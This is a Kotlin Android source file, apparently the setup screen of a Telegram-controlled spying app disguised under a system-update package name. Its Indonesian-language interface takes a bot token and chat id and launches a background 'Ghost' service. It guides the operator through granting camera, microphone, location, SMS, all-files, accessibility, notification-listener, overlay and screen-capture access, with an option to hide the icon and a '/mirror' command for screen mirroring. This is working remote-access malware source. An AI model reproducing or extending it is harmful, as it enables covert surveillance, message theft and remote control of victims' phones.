package com.sys.upd

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView

class Main : Activity() {
    private lateinit var stat: TextView
    private var startAfterPerm = false

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val me: Context = this
        runCatching { Keep.boot(this) }
        if (Cfg.ready(me)) runCatching { Keep.battery(me) }
        val l = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 96, 48, 48)
        }
        val tok = EditText(this).apply {
            hint = "token bot"
            setText(Cfg.token(me))
        }
        val cid = EditText(this).apply {
            hint = "chat id kamu"
            val cur = Cfg.chat(me)
            setText(if (cur == 0L) "" else cur.toString())
        }
        stat = TextView(this)

        l.addView(TextView(this).apply { text = "Setup" })
        l.addView(tok)
        l.addView(cid)

        l.addView(Button(this).apply {
            text = "Ambil chat id otomatis"
            setOnClickListener {
                val t = tok.text.toString().trim()
                if (t.isEmpty()) { stat.text = "isi token dulu"; return@setOnClickListener }
                Cfg.save(me, t, Cfg.chat(me))
                stat.text = "mengambil... kirim /start ke bot"
                Thread {
                    val id = Bot.lastChat(me)
                    runOnUiThread {
                        if (id != null) { cid.setText(id.toString()); stat.text = "chat id terisi" }
                        else stat.text = "belum ada pesan ke bot"
                    }
                }.start()
            }
        })

        l.addView(Button(this).apply {
            text = "Simpan & jalankan"
            setOnClickListener { save(tok, cid) }
        })

        l.addView(Button(this).apply {
            text = "Izin lengkap"
            setOnClickListener { perms() }
        })

        l.addView(Button(this).apply {
            text = "Akses semua file"
            setOnClickListener {
                runCatching {
                    startActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:$packageName")))
                }.onFailure {
                    startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION))
                }
            }
        })

        l.addView(Button(this).apply {
            text = "Baterai tanpa batas"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")))
            }
        })

        l.addView(Button(this).apply {
            text = "Izin overlay"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")))
            }
        })

        l.addView(Button(this).apply {
            text = "Aktifkan aksesibilitas"
            setOnClickListener { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        })

        l.addView(Button(this).apply {
            text = "Aktifkan akses notifikasi"
            setOnClickListener {
                startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
            }
        })

        l.addView(Button(this).apply {
            text = "Tampilkan ikon"
            setOnClickListener { Cmd.run(me, "/icon_on") }
        })

        l.addView(Button(this).apply {
            text = "Autostart OEM"
            setOnClickListener { Keep.battery(me); Keep.oem(me) }
        })

        l.addView(Button(this).apply {
            text = "Status watchdog"
            setOnClickListener { stat.text = Keep.report(me) }
        })

        l.addView(stat)
        setContentView(ScrollView(this).apply { addView(l) })
        if (intent?.getBooleanExtra("proj", false) == true) askProj()

        if (Cfg.ready(me)) {
            stat.text = "sudah terkonfigurasi, menjalankan..."
            start()
            if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
                stat.text = "jalan. beri akses semua file untuk upload/download"
            }
        }
    }

    private fun save(tok: EditText, cid: EditText) {
        val t = tok.text.toString().trim()
        val i = cid.text.toString().trim().toLongOrNull() ?: 0L
        if (!Regex("^\\d{6,}:[A-Za-z0-9_-]{30,}$").matches(t)) {
            stat.text = "format token salah (contoh 123456789:AA...)"
            return
        }
        if (i == 0L) { stat.text = "chat id kosong"; return }
        Cfg.save(this, t, i)
        stat.text = "memvalidasi token..."
        Thread {
            val uname = Bot.me(this)
            runOnUiThread {
                if (uname == null) stat.text = "token ditolak Telegram"
                else { stat.text = "valid: @$uname"; start() }
            }
        }.start()
    }

    private fun start() {
        if (Build.VERSION.SDK_INT >= 33 &&
            checkSelfPermission("android.permission.POST_NOTIFICATIONS") !=
            PackageManager.PERMISSION_GRANTED) {
            startAfterPerm = true
            requestPermissions(arrayOf("android.permission.POST_NOTIFICATIONS"), 2)
            return
        }
        Ghost.up(this)
        stat.text = "service jalan"
    }

    override fun onRequestPermissionsResult(r: Int, p: Array<out String>, g: IntArray) {
        super.onRequestPermissionsResult(r, p, g)
        if (r == 2 && startAfterPerm) { startAfterPerm = false; start() }
    }

    private fun perms() {
        val list = mutableListOf(
            "android.permission.CAMERA",
            "android.permission.RECORD_AUDIO",
            "android.permission.ACCESS_FINE_LOCATION",
            "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.READ_SMS"
        )
        if (Build.VERSION.SDK_INT >= 33) list.add("android.permission.POST_NOTIFICATIONS")
        runCatching { requestPermissions(list.toTypedArray(), 1) }
    }

    private fun askProj() {
        val m = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        runCatching { startActivityForResult(m.createScreenCaptureIntent(), Proj.REQ) }
    }

    override fun onActivityResult(r: Int, code: Int, data: Intent?) {
        super.onActivityResult(r, code, data)
        if (r != Proj.REQ) return
        if (code != RESULT_OK || data == null) { stat.text = "izin rekam layar ditolak"; return }
        Proj.set(code, data)
        Ghost.up(this)
        stat.text = "izin tersimpan, balik ke chat lalu kirim /mirror"
        Thread {
            Thread.sleep(800)
            Ghost.self?.promote(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
        }.start()
    }
}
